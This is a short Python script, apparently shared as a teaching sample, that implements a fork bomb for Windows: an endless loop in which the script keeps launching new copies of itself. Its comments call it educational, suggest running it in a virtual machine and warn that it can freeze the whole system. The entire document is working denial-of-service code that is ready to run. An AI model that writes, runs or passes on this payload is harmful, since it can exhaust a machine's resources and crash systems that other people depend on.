# Fork bomb for Windows (Python) - for education only.
# Run it in a VM or a test machine. It can freeze the whole system.
# Stop it by restarting the machine.

import subprocess
import sys

while True:
    subprocess.Popen([sys.executable, sys.argv[0]])
